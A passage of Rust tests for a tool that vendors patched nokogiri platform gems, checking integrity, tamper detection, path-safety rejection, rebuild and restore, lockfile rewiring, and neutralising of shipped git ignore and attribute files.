            let asked: Vec<String> = server
                .received_requests()
                .await
                .unwrap_or_default()
                .iter()
                .map(|request| request.url.path().to_string())
                .collect();
            assert!(
                !asked
                    .iter()
                    .any(|path| path.ends_with("/nokogiri-1.18.10.gem")),
                "the ruby gem is not downloaded: {asked:?}"
            );
            assert_eq!(
                asked.len(),
                8,
                "per platform: its patch's reference (all asked before any download), then \
                 that patch's own fetch (its reference, its gem and its stub): {asked:?}"
            );
            assert_eq!(
                asked[..2],
                [
                    "/v0/orgs/acme/patches/package",
                    "/v0/orgs/acme/patches/package"
                ],
                "every platform is settled before a gem is downloaded: {asked:?}"
            );
            assert_eq!(
                tokio::fs::read(root.join(rel(UUID)).join(LINUX).join(RB))
                    .await
                    .unwrap(),
                RB_PATCHED
            );
            assert_eq!(
                tokio::fs::read(installed.join(RB)).await.unwrap(),
                RB_PRISTINE,
                "the installed copy is not touched"
            );
        }

        /// A patch that names the `nokogiri.gemspec` the platform gems
        /// ship vendors: each served gem is held to it, each tree then
        /// carries its stub there, a second run finds the copy in sync,
        /// and the copy verifies. A served gem whose own gemspec is not
        /// the one the patch names is refused.
        #[tokio::test]
        async fn a_patch_naming_the_gems_own_gemspec_vendors_platform_trees() {
            const OWN: &str = "nokogiri.gemspec";
            const SHIPPED: &[u8] =
                b"Gem::Specification.new do |spec|\n  spec.name = \"nokogiri\"\nend\n";
            let shipping = |platform: &'static str, gemspec: &[u8]| Served {
                gem: Some(make_gem(&[
                    (RB, RB_PATCHED),
                    (SO, platform.as_bytes()),
                    (OWN, gemspec),
                ])),
                ..served(platform)
            };
            let files = [(RB, RB_PRISTINE, RB_PATCHED), (OWN, SHIPPED, SHIPPED)];

            let (_tmp, root, _) = project(&lock(None)).await;
            let record = record(UUID, &files);
            let (server, cfg) =
                service(UUID, &[shipping(DARWIN, SHIPPED), shipping(LINUX, SHIPPED)]).await;
            let entry = vendor_and_persist(&root, &record, &cfg).await;
            for platform in [DARWIN, LINUX] {
                assert_eq!(
                    tokio::fs::read(root.join(rel(UUID)).join(platform).join(OWN))
                        .await
                        .unwrap(),
                    stub(platform)
                );
            }
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
            let asked = ts::request_count(&server).await;
            let (again, rebuilt, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(again.success, "{:?}", again.error);
            assert!(rebuilt.is_none(), "no new ledger entry");
            assert!(warnings.is_empty(), "{warnings:?}");
            assert_eq!(ts::request_count(&server).await, asked);

            let (_tmp, root, _) = project(&lock(None)).await;
            let before = ts::tree_snapshot(&root);
            let (_server, cfg) = service(
                UUID,
                &[shipping(DARWIN, SHIPPED), shipping(LINUX, b"other\n")],
            )
            .await;
            let (code, detail) =
                unwrap_refused(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert_eq!(code, "vendor_prebuilt_required");
            assert!(detail.contains("does not carry its patch"), "{detail}");
            assert_eq!(ts::tree_snapshot(&root), before);
        }

        /// An installed ruby-platform copy of the gem (compiled on this
        /// machine) beside a lock that pins platform gems: the extensions
        /// its gemspec declares are not the prebuilt trees', so they are no
        /// refusal.
        #[tokio::test]
        async fn a_compiled_ruby_install_beside_a_platform_lock_still_vendors() {
            let (tmp, root, record) = project(&lock(None)).await;
            let home = tmp.path().join("gem_home");
            let installed = home.join("gems/nokogiri-1.18.10");
            tokio::fs::create_dir_all(&installed).await.unwrap();
            tokio::fs::create_dir_all(home.join("specifications"))
                .await
                .unwrap();
            tokio::fs::write(
                home.join("specifications/nokogiri-1.18.10.gemspec"),
                "Gem::Specification.new do |s|\n  s.name = \"nokogiri\"\n  s.extensions = [\"ext/nokogiri/extconf.rb\"]\nend\n",
            )
            .await
            .unwrap();
            let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let (result, entry, _) =
                unwrap_done(vendor(&root, &installed, &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            assert_eq!(entry.unwrap().gem_tree_platforms(), [DARWIN, LINUX]);
        }

        /// A prebuild is verified against its served integrity like the ruby
        /// gem, and a patched file it ships must be the patched one: either
        /// failure refuses with nothing written.
        #[tokio::test]
        async fn a_tampered_or_unpatched_prebuild_is_refused_with_nothing_written() {
            let tampered = Served {
                gem_sha512: Some(sri_sha512(b"some other bytes")),
                ..served(LINUX)
            };
            let unpatched = Served {
                gem: Some(make_gem(&[(RB, RB_PRISTINE), (SO, &b"so"[..])])),
                ..served(LINUX)
            };
            let native_stub = Served {
                stub: Some(
                    String::from_utf8(stub(LINUX))
                        .unwrap()
                        .replace(
                            "  s.require_paths",
                            "  s.extensions = [\"ext/nokogiri/extconf.rb\".freeze]\n  s.require_paths",
                        )
                        .into_bytes(),
                ),
                ..served(LINUX)
            };
            for (bad, code) in [
                (tampered, "vendor_prebuilt_integrity_mismatch"),
                (unpatched, "vendor_prebuilt_required"),
                (native_stub, "native_extensions_unsupported"),
            ] {
                let (_tmp, root, record) = project(&lock(None)).await;
                let before = ts::tree_snapshot(&root);
                let (_server, cfg) = service(UUID, &[served(DARWIN), bad]).await;
                for dry_run in [true, false] {
                    let (refused, detail) = unwrap_refused(
                        vendor(&root, &not_installed(&root), &record, &cfg, dry_run).await,
                    );
                    assert_eq!(refused, code, "{detail}");
                    assert!(detail.contains(LINUX), "{detail}");
                    assert_eq!(ts::tree_snapshot(&root), before, "{code} dry_run={dry_run}");
                }
            }
        }

        /// A patch of a source the platform gem never shipped (it ships the
        /// compiled extension) vendors: the prebuild carries the patched
        /// files it does ship. One rule then judges a tree wherever it is
        /// judged (the download, a re-run's in-sync test, the check): a
        /// patched file it holds is the patched one, and one it lacks is no
        /// mismatch; the ledger's inventory vouches for every byte of the
        /// tree; and with no inventory the tree must hold a patched file.
        #[tokio::test]
        async fn a_patch_of_unshipped_sources_vendors_and_verifies_by_inventory() {
            const EXTRA: &str = "lib/nokogiri/extra.rb";
            const EXTRA_PATCHED: &[u8] = b"# extra, patched\n";
            let with_extra = |platform: &'static str| Served {
                gem: Some(make_gem(&[
                    (RB, RB_PATCHED),
                    (EXTRA, EXTRA_PATCHED),
                    (SO, platform.as_bytes()),
                ])),
                ..served(platform)
            };
            let (_tmp, root, _) = project(&lock(None)).await;
            let record = record(
                UUID,
                &[
                    (RB, RB_PRISTINE, RB_PATCHED),
                    (EXTRA, &b"# extra\n"[..], EXTRA_PATCHED),
                    (C, &b"pristine C\n"[..], &b"patched C\n"[..]),
                ],
            );
            let (_server, cfg) = service(UUID, &[with_extra(DARWIN), with_extra(LINUX)]).await;
            let entry = vendor_and_persist(&root, &record, &cfg).await;
            let tree = root.join(rel(UUID)).join(LINUX);
            assert!(!tree.join(C).exists());
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
            let corrupt = |reason: &str| ArtifactHealth::Corrupt {
                reason: reason.to_string(),
            };

            // No inventory says which files were vendored: the unshipped
            // source is accepted, also for an entry synthesized from the
            // lock (no platforms either), which reads the trees off the
            // artifact.
            let mut bare = entry.clone();
            bare.artifact.file_inventory = None;
            assert_eq!(
                check_vendored_artifact(&root, &bare, &record).await,
                ArtifactHealth::Healthy
            );
            bare.gem_builds.clear();
            assert_eq!(
                check_vendored_artifact(&root, &bare, &record).await,
                ArtifactHealth::Healthy
            );
            // A tree holding none of the patched files is vouched for by
            // the inventory; with none, nothing vouches for it.
            let unshipped = record_of(&record, &[C]);
            assert_eq!(
                check_vendored_artifact(&root, &entry, &unshipped).await,
                ArtifactHealth::Healthy
            );
            assert_eq!(
                check_vendored_artifact(&root, &bare, &unshipped).await,
                corrupt("file_not_found")
            );

            // A patched file the inventory lists and the tree no longer
            // holds was vendored and then lost. The check says so, and the
            // next run rebuilds the copy instead of calling it in sync.
            tokio::fs::remove_file(tree.join(EXTRA)).await.unwrap();
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                corrupt("vendor_inventory_mismatch")
            );
            let (result, rebuilt, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            assert!(
                warnings.iter().any(|w| w.code == "vendor_artifact_rebuilt"),
                "{warnings:?}"
            );
            assert!(rebuilt.is_some(), "a refreshed entry");
            assert_eq!(
                tokio::fs::read(tree.join(EXTRA)).await.unwrap(),
                EXTRA_PATCHED
            );
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );

            // Drift in ONE platform's tree fails the whole copy.
            tokio::fs::write(tree.join(SO), b"another binary")
                .await
                .unwrap();
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                corrupt("vendor_inventory_mismatch")
            );
            tokio::fs::write(tree.join(RB), RB_PRISTINE).await.unwrap();
            for entry in [&entry, &bare] {
                assert_eq!(
                    check_vendored_artifact(&root, entry, &record).await,
                    corrupt("vendor_hash_mismatch")
                );
            }

            // A platform the ledger names must be a plain directory name.
            let mut poisoned = entry.clone();
            poisoned.gem_builds[0].platform = "../x".to_string();
            assert_eq!(
                check_vendored_artifact(&root, &poisoned, &record).await,
                ArtifactHealth::Unverifiable {
                    reason: "vendor_path_unsafe".to_string()
                }
            );
        }

        /// The usual nokogiri patch touches only files no precompiled gem
        /// ships (`patches/…`, `dependencies.yml`): it lives entirely in the
        /// binaries the prebuild was rebuilt with. Such a prebuild vendors,
        /// on the strength of its download's integrity check, and is then
        /// vouched for by the ledger's inventory: the in-sync test of a
        /// re-run and the check both pass, and both catch a tampered binary.
        #[tokio::test]
        async fn a_prebuild_holding_none_of_the_patched_files_vendors_and_verifies_by_inventory() {
            let (_tmp, root, _) = project(&lock(None)).await;
            let record = record(UUID, &[(C, &b"pristine C\n"[..], &b"patched C\n"[..])]);
            let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let before = ts::tree_snapshot(&root);
            let (preview, ..) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, true).await);
            assert!(preview.success, "{:?}", preview.error);
            assert_eq!(ts::tree_snapshot(&root), before, "a dry run writes nothing");

            let entry = vendor_and_persist(&root, &record, &cfg).await;
            let tree = root.join(rel(UUID)).join(LINUX);
            assert!(!tree.join(C).exists(), "the prebuild ships no patched file");
            let inventory = entry.artifact.file_inventory.as_ref().expect("inventory");
            assert!(inventory.contains_key(&format!("{LINUX}/{SO}")));
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
            // A second run is in sync and asks the service nothing.
            let requests = ts::request_count(&server).await;
            let (again, rerun_entry, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(again.success, "{:?}", again.error);
            assert!(rerun_entry.is_none() && warnings.is_empty(), "{warnings:?}");
            assert_eq!(ts::request_count(&server).await, requests);

            // Without the inventory nothing vouches for such a tree.
            let mut bare = entry.clone();
            bare.artifact.file_inventory = None;
            assert_eq!(
                check_vendored_artifact(&root, &bare, &record).await,
                ArtifactHealth::Corrupt {
                    reason: "file_not_found".to_string()
                }
            );

            // A tampered binary: the check reports it, and the next run
            // rebuilds the copy instead of calling it in sync.
            tokio::fs::write(tree.join(SO), b"another binary")
                .await
                .unwrap();
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Corrupt {
                    reason: "vendor_inventory_mismatch".to_string()
                }
            );
            let (result, rebuilt, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            assert!(
                warnings.iter().any(|w| w.code == "vendor_artifact_rebuilt"),
                "{warnings:?}"
            );
            assert!(rebuilt.is_some(), "a refreshed entry");
            assert_eq!(
                tokio::fs::read(tree.join(SO)).await.unwrap(),
                LINUX.as_bytes()
            );
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
        }

        /// A file planted outside every locked platform's tree (at the copy
        /// root, or as the tree of a platform the lock does not name, which
        /// bundler's glob would load once that platform is added) is one
        /// the ledger's inventory does not list. The check rejects it, and
        /// so does the in-sync test of a re-run, which rebuilds the copy.
        #[tokio::test]
        async fn a_file_planted_outside_the_locked_trees_is_not_in_sync() {
            let (_tmp, root, record) = project(&lock(None)).await;
            let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let entry = vendor_and_persist(&root, &record, &cfg).await;
            let copy = root.join(rel(UUID));
            for planted in [
                copy.join("planted.rb"),
                copy.join("x64-mingw-ucrt").join(SO),
            ] {
                tokio::fs::create_dir_all(planted.parent().unwrap())
                    .await
                    .unwrap();
                tokio::fs::write(&planted, b"unpatched").await.unwrap();
                assert_eq!(
                    check_vendored_artifact(&root, &entry, &record).await,
                    ArtifactHealth::Corrupt {
                        reason: "vendor_inventory_mismatch".to_string()
                    }
                );
                let (result, rebuilt, warnings) =
                    unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
                assert!(result.success, "{:?}", result.error);
                assert!(
                    warnings.iter().any(|w| w.code == "vendor_artifact_rebuilt"),
                    "{warnings:?}"
                );
                assert!(rebuilt.is_some(), "a refreshed entry");
                assert!(!planted.exists(), "the rebuild drops {planted:?}");
                assert_eq!(
                    check_vendored_artifact(&root, &entry, &record).await,
                    ArtifactHealth::Healthy
                );
            }
        }

        /// `record` with only `files`.
        fn record_of(record: &PatchRecord, files: &[&str]) -> PatchRecord {
            let mut only = record.clone();
            only.files.retain(|file, _| files.contains(&file.as_str()));
            only
        }

        /// A wired copy that lost one platform's tree is rebuilt in full by
        /// the next run (Gemfile and lock untouched), and `repair`'s restore
        /// rebuilds it from the ledger's platforms and inventory.
        #[tokio::test]
        async fn a_lost_platform_tree_is_rebuilt_by_a_rerun_and_by_restore() {
            let (_tmp, root, record) = project(&lock(Some(&checksums(&sha('a'), &sha('b'))))).await;
            let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let entry = vendor_and_persist(&root, &record, &cfg).await;
            let tree = root.join(rel(UUID)).join(LINUX);
            let wired = (
                text(root.join(GEMFILE)).await,
                text(root.join(GEMFILE_LOCK)).await,
            );

            tokio::fs::remove_dir_all(&tree).await.unwrap();
            let (result, rebuilt, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            assert!(
                warnings.iter().any(|w| w.code == "vendor_artifact_rebuilt"),
                "{warnings:?}"
            );
            let rebuilt = rebuilt.expect("a refreshed entry");
            assert_eq!(rebuilt.gem_tree_platforms(), [DARWIN, LINUX]);
            assert!(rebuilt.wiring.is_empty(), "the first run's records ride on");
            assert_eq!(tokio::fs::read(tree.join(RB)).await.unwrap(), RB_PATCHED);
            assert_eq!(
                (
                    text(root.join(GEMFILE)).await,
                    text(root.join(GEMFILE_LOCK)).await
                ),
                wired
            );

            // The uuid dir's git metadata is not part of the copy: restore
            // swaps the copy in from a stage of its own and writes the
            // metadata where the project keeps it.
            let uuid_dir = root.join(format!(".socket/vendor/gem/{UUID}"));
            let metadata = [
                (".gitignore", "!*\n"),
                (".gitattributes", crate::vendor::npm_dir::UUID_GITATTRIBUTES),
            ];
            for (file, text_of) in metadata {
                assert_eq!(text(uuid_dir.join(file)).await, text_of, "{file}");
                tokio::fs::remove_file(uuid_dir.join(file)).await.unwrap();
            }
            tokio::fs::remove_dir_all(&tree).await.unwrap();
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Corrupt {
                    reason: "file_not_found".to_string()
                }
            );
            crate::vendor::redownload::restore(&root, &entry, &record, &cfg)
                .await
                .expect("restore");
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
            for (file, text_of) in metadata {
                assert_eq!(text(uuid_dir.join(file)).await, text_of, "restore: {file}");
            }

            // An in-sync re-run puts back metadata that went missing, asks
            // the service nothing, and leaves a dry run's tree alone.
            let requests = ts::request_count(&server).await;
            for (file, _) in metadata {
                tokio::fs::remove_file(uuid_dir.join(file)).await.unwrap();
            }
            let lost = ts::tree_snapshot(&root);
            let (preview, ..) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, true).await);
            assert!(preview.success, "{:?}", preview.error);
            assert_eq!(ts::tree_snapshot(&root), lost, "a dry run writes nothing");
            let (again, entry_again, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(again.success, "{:?}", again.error);
            // Platform gems name the pair they wrote too (#2471).
            assert!(entry_again.is_none(), "the ledger entry stays as it is");
            let codes: Vec<&str> = warnings.iter().map(|w| w.code).collect();
            assert_eq!(codes, [crate::vendor::GIT_METADATA_WRITTEN]);
            for (file, text_of) in metadata {
                assert_eq!(text(uuid_dir.join(file)).await, text_of, "re-run: {file}");
            }
            assert_eq!(ts::request_count(&server).await, requests);
        }

        /// A lock wired to the copy whose CHECKSUMS entry of one platform
        /// still carries a registry token is not in sync: refused with the
        /// repair path, like the plain entry's.
        #[tokio::test]
        async fn a_stale_platform_checksum_token_is_refused_on_a_rerun() {
            let (_tmp, root, record) = project(&lock(Some(&checksums(&sha('a'), &sha('b'))))).await;
            let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            vendor_and_persist(&root, &record, &cfg).await;
            // (`\n` + two spaces: the CHECKSUMS entry, not the PATH spec.)
            let wired = text(root.join(GEMFILE_LOCK)).await;
            let stale = wired.replace(
                "\n  nokogiri (1.18.10-x86_64-linux-gnu)\n",
                &format!("\n  nokogiri (1.18.10-x86_64-linux-gnu){}\n", sha('b')),
            );
            assert_ne!(stale, wired);
            tokio::fs::write(root.join(GEMFILE_LOCK), &stale)
                .await
                .unwrap();
            let (code, _) =
                unwrap_refused(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert_eq!(code, "vendor_stale_lock_checksum");
            assert_eq!(text(root.join(GEMFILE_LOCK)).await, stale);
        }

        /// A patch update (new uuid, same gem) over a lock real bundler
        /// wrote, where only the platform it downloaded has a registry
        /// CHECKSUMS token: the blocks move to the new uuid's section, and
        /// the first run's originals — carried forward by the ledger — still
        /// restore both files byte for byte.
        #[tokio::test]
        async fn a_patch_update_rewires_the_platform_blocks_and_still_reverts() {
            let lock_before = lock(Some(&checksums(&sha('a'), "")));
            let (_tmp, root, record_a) = project(&lock_before).await;
            let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let first = vendor_and_persist(&root, &record_a, &cfg).await;
            let rec = first
                .wiring
                .iter()
                .find(|w| w.kind == LOCK_CHECKSUM_WIRING_KIND)
                .expect("a checksum record");
            assert_eq!(
                rec.new,
                Some(serde_json::json!(["  nokogiri (1.18.10-arm64-darwin)"])),
                "only the rewritten entry is recorded"
            );

            let record_b = PatchRecord {
                uuid: UUID_B.to_string(),
                ..record_a.clone()
            };
            let (_server, cfg) = service(UUID_B, &[served(DARWIN), served(LINUX)]).await;
            let second = vendor_and_persist(&root, &record_b, &cfg).await;
            assert_eq!(second.uuid, UUID_B);
            assert_eq!(second.gem_tree_platforms(), [DARWIN, LINUX]);
            assert_eq!(
                text(root.join(GEMFILE_LOCK)).await,
                vendored(&rel(UUID_B), Some(&checksums("", "")))
            );
            assert!(text(root.join(GEMFILE)).await.contains(&rel(UUID_B)));

            let reverted = revert_gem(&second, &root, false).await;
            assert!(reverted.success, "{:?}", reverted.error);
            assert!(reverted.warnings.is_empty(), "{:?}", reverted.warnings);
            assert_eq!(text(root.join(GEMFILE)).await, GEMFILE_NOKO);
            assert_eq!(text(root.join(GEMFILE_LOCK)).await, lock_before);
            assert!(!root.join(format!(".socket/vendor/gem/{UUID_B}")).exists());
        }

        /// What git says of `path` (project-relative) in the work tree at
        /// `root`: `git <args> -- <path>`, trimmed.
        fn git(root: &Path, args: &[&str], path: &str) -> String {
            let git = crate::utils::process::resolve_tool("git").expect("git");
            let out = std::process::Command::new(git)
                .arg("-C")
                .arg(root)
                .args(args)
                .arg("--")
                .arg(path)
                .output()
                .expect("git runs");
            String::from_utf8_lossy(&out.stdout).trim().to_string()
        }

        /// The prebuilt binaries are committable, byte for byte: a project
        /// rule that ignores them by pattern (`*.so`) is overridden by the
        /// uuid dir's own `.gitignore`, and a project filter on them (a Git
        /// LFS rule) by its `.gitattributes`, the pair every backend that
        /// commits binaries writes. A rule nothing under the uuid dir can
        /// override (one that ignores a directory above it) refuses the gem
        /// before anything is downloaded, in a dry run as in a wet one.
        #[tokio::test]
        async fn prebuilt_binaries_git_would_not_commit_are_re_included_or_refused() {
            for (rules, refused_code) in [
                ("*.so\n*.bundle\n", None),
                ("/.socket/vendor/gem/\n", Some("vendor_artifact_gitignored")),
            ] {
                let (_tmp, root, record) = project(&lock(None)).await;
                if ts::git_project(&root, rules).is_none() {
                    return; // no git, nothing to commit
                }
                tokio::fs::write(
                    root.join(".gitattributes"),
                    "*.so filter=lfs diff=lfs merge=lfs -text\n",
                )
                .await
                .unwrap();
                let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
                let uuid_dir = root.join(format!(".socket/vendor/gem/{UUID}"));
                match refused_code {
                    None => {
                        let outcome =
                            vendor(&root, &not_installed(&root), &record, &cfg, false).await;
                        let (result, entry, warnings) = unwrap_done(outcome);
                        assert!(result.success, "{:?}", result.error);
                        assert!(entry.is_some());
                        assert!(
                            !warnings.iter().any(|w| w.code.contains("gitignore")),
                            "{warnings:?}"
                        );
                        assert_eq!(text(uuid_dir.join(".gitignore")).await, "!*\n");
                        assert_eq!(
                            text(uuid_dir.join(".gitattributes")).await,
                            crate::vendor::npm_dir::UUID_GITATTRIBUTES
                        );
                        let binary = format!("{}/{DARWIN}/{SO}", rel(UUID));
                        assert_eq!(
                            crate::vendor::npm_dir::gitignored(&root, &[binary.clone()]).await,
                            None,
                            "git commits the prebuilt binary"
                        );
                        assert_eq!(
                            git(&root, &["check-attr", "filter"], &binary),
                            format!("{binary}: filter: unset"),
                            "and commits its bytes, not what the project's LFS filter makes of them"
                        );
                    }
                    Some(code) => {
                        let before = ts::tree_snapshot(&root);
                        for dry_run in [true, false] {
                            let (refused, detail) = unwrap_refused(
                                vendor(&root, &not_installed(&root), &record, &cfg, dry_run).await,
                            );
                            assert_eq!(refused, code, "dry_run={dry_run}: {detail}");
                            assert_eq!(ts::tree_snapshot(&root), before, "dry_run={dry_run}");
                        }
                        assert_eq!(
                            ts::request_count(&server).await,
                            0,
                            "refused before the service is asked for anything"
                        );
                        assert!(!root.join(".socket/vendor").exists());
                    }
                }
            }
        }

        /// A prebuild that ships a `.gitignore` of its own (its repository's,
        /// swept into the gem) would hide files from git below the uuid
        /// dir's `!*`, where no rule of the project's reaches. Each is
        /// emptied in the copy, at any depth, and reported; the ledger's
        /// inventory is of the tree as vendored, so the check passes and
        /// `repair`'s restore reproduces it. One the patch itself rewrites
        /// keeps the patch's bytes.
        #[tokio::test]
        async fn a_gitignore_a_prebuild_ships_is_emptied_in_the_copy() {
            const NESTED: &str = "lib/nokogiri/.gitignore";
            const PATCHED_IGNORE: &str = "ext/.gitignore";
            let shipping = |platform: &'static str| Served {
                gem: Some(make_gem(&[
                    (RB, RB_PATCHED),
                    (SO, platform.as_bytes()),
                    (".gitignore", &b"*.so\n*.bundle\n"[..]),
                    (NESTED, &b"nokogiri.so\n"[..]),
                    (PATCHED_IGNORE, &b"# the patch's own\n"[..]),
                ])),
                ..served(platform)
            };
            let (_tmp, root, _) = project(&lock(None)).await;
            let record = record(
                UUID,
                &[
                    (RB, RB_PRISTINE, RB_PATCHED),
                    (PATCHED_IGNORE, &b"*.o\n"[..], &b"# the patch's own\n"[..]),
                ],
            );
            if ts::git_project(&root, "*.so\n").is_none() {
                return; // no git, nothing to commit
            }
            let (_server, cfg) = service(UUID, &[shipping(DARWIN), shipping(LINUX)]).await;
            let (result, entry, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            let neutralized: Vec<_> = warnings
                .iter()
                .filter(|w| w.code == "vendor_gem_gitignore_neutralized")
                .collect();
            assert_eq!(neutralized.len(), 1, "{warnings:?}");
            for file in [
                format!("{DARWIN}/.gitignore"),
                format!("{DARWIN}/{NESTED}"),
                format!("{LINUX}/.gitignore"),
            ] {
                assert!(neutralized[0].detail.contains(&file), "{neutralized:?}");
            }
            assert!(
                !neutralized[0].detail.contains(PATCHED_IGNORE),
                "{neutralized:?}"
            );
            ts::persist(&root, NOKO, entry.expect("a ledger entry")).await;
            let entry = crate::vendor::load_state(&root).await.unwrap().entries[NOKO].clone();

            let copy = root.join(rel(UUID));
            let emptied = |copy: &Path| {
                for platform in [DARWIN, LINUX] {
                    let tree = copy.join(platform);
                    for file in [".gitignore", NESTED] {
                        assert_eq!(std::fs::read(tree.join(file)).unwrap(), b"", "{file}");
                    }
                    assert_eq!(
                        std::fs::read(tree.join(PATCHED_IGNORE)).unwrap(),
                        b"# the patch's own\n"
                    );
                }
            };
            emptied(&copy);
            let binary = format!("{}/{LINUX}/{SO}", rel(UUID));
            assert_eq!(
                crate::vendor::npm_dir::gitignored(&root, &[binary]).await,
                None,
                "git commits the prebuilt binary"
            );
            // The inventory is of the tree as vendored: it lists the
            // emptied files, the check passes, and a second run is in sync.
            let inventory = entry.artifact.file_inventory.as_ref().expect("inventory");
            assert!(inventory.contains_key(&format!("{LINUX}/{NESTED}")));
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
            let (again, rerun_entry, _) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(again.success && rerun_entry.is_none(), "{:?}", again.error);

            // `repair`'s restore reproduces the same tree from the service.
            tokio::fs::remove_dir_all(copy.join(LINUX)).await.unwrap();
            crate::vendor::redownload::restore(&root, &entry, &record, &cfg)
                .await
                .expect("restore");
            emptied(&copy);
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
        }

        /// #2483: a prebuild that ships a `.gitattributes` of its own whose
        /// rules convert a file of its tree would have git commit other
        /// bytes than the ledger records. It is emptied in the copy and
        /// reported; the check passes, a second run is in sync and
        /// `repair`'s restore reproduces the tree. A copy an earlier
        /// release vendored, whose inventory records the file as shipped,
        /// is restored as that release wrote it.
        #[tokio::test]
        async fn a_gitattributes_a_prebuild_ships_is_emptied_in_the_copy() {
            const ATTRS: &str = ".gitattributes";
            const SHIPPED: &[u8] = b"*.rb text eol=lf\n";
            const CRLF: &str = "lib/nokogiri/crlf.rb";
            let shipping = |platform: &'static str| Served {
                gem: Some(make_gem(&[
                    (RB, RB_PATCHED),
                    (SO, platform.as_bytes()),
                    (ATTRS, SHIPPED),
                    (CRLF, &b"a\r\nb\r\n"[..]),
                ])),
                ..served(platform)
            };
            let (_tmp, root, record) = project(&lock(None)).await;
            if ts::git_project(&root, "").is_none() {
                return; // no git, nothing to commit
            }
            let (_server, cfg) = service(UUID, &[shipping(DARWIN), shipping(LINUX)]).await;
            let (result, entry, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            let neutralized: Vec<_> = warnings
                .iter()
                .filter(|w| w.code == "vendor_gem_gitattributes_neutralized")
                .collect();
            assert_eq!(neutralized.len(), 1, "{warnings:?}");
            for platform in [DARWIN, LINUX] {
                let file = format!("{platform}/{ATTRS}");
                assert!(neutralized[0].detail.contains(&file), "{neutralized:?}");
            }
            ts::persist(&root, NOKO, entry.expect("a ledger entry")).await;
            let mut entry = crate::vendor::load_state(&root).await.unwrap().entries[NOKO].clone();

            let copy = root.join(rel(UUID));
            let holds = |copy: &Path, bytes: &[u8]| {
                for platform in [DARWIN, LINUX] {
                    let file = copy.join(platform).join(ATTRS);
                    assert_eq!(std::fs::read(file).unwrap(), bytes, "{platform}");
                }
            };
            holds(&copy, b"");
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
            let (again, rerun_entry, _) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(again.success && rerun_entry.is_none(), "{:?}", again.error);

            tokio::fs::remove_dir_all(copy.join(LINUX)).await.unwrap();
            crate::vendor::redownload::restore(&root, &entry, &record, &cfg)
                .await
                .expect("restore");
            holds(&copy, b"");
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );

            // The entry as an earlier release wrote it: the file as shipped.
            for platform in [DARWIN, LINUX] {
                std::fs::write(copy.join(platform).join(ATTRS), SHIPPED).unwrap();
            }
            entry.artifact.file_inventory = Some(
                crate::vendor::verify::compute_dir_inventory(&copy)
                    .await
                    .unwrap(),
            );
            tokio::fs::remove_dir_all(copy.join(LINUX)).await.unwrap();
            crate::vendor::redownload::restore(&root, &entry, &record, &cfg)
                .await
                .expect("restore");
            holds(&copy, SHIPPED);
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );

            // An in-sync run over that copy names the files left as shipped.
            ts::persist(&root, NOKO, entry).await;
            let (again, rerun_entry, warnings) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(again.success && rerun_entry.is_none(), "{:?}", again.error);
            let [warning] = warnings.as_slice() else {
                panic!("one advisory: {warnings:?}");
            };
            assert_eq!(warning.code, "vendor_gem_copy_gitattributes");
            for platform in [DARWIN, LINUX] {
                let file = format!("{platform}/{ATTRS}");
                assert!(warning.detail.contains(&file), "{warning:?}");
            }
            holds(&copy, SHIPPED);
        }

        /// The stub gemspec written into each platform tree is a file of
        /// the copy like any other: a shipped rule that names only it
